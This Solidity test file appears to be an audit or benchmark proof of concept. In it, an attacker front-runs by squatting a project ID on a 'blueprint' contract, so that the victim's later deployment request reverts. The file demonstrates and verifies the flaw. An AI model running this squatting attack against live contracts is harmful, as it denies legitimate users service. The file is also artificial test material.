// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_533_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address alice = address(0xA11CE1);
        address attacker = address(0xBAD);

        _victim(alice);
        _attacker(attacker);

        bytes4 sel = bytes4(keccak256("createProjectIDAndDeploymentRequest(bytes32,string,string)"));

        // Probe 1: Alice legitimately creates project1 + deployment request
        bytes32 pid1 = keccak256("project1");
        bytes memory data1 = abi.encodeWithSelector(sel, pid1, "proposal1", "https://server1");
        vm.prank(alice);
        bool okBefore = _probe("createDeploymentRequest", address(blueprint), data1);
        assertTrue(okBefore, "legit op before should succeed");

        // Attacker front-runs by squatting project2 with a proposal request
        bytes32 pid2 = keccak256("project2");
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(pid2, "x", "y");

        // Probe 2: Alice's fresh deployment request on project2 now reverts
        bytes memory data2 = abi.encodeWithSelector(sel, pid2, "proposal2", "https://server2");
        vm.prank(alice);
        bool okAfter = _probe("createDeploymentRequest", address(blueprint), data2);
        assertFalse(okAfter, "legit op after should revert due to squatting");
    }
}
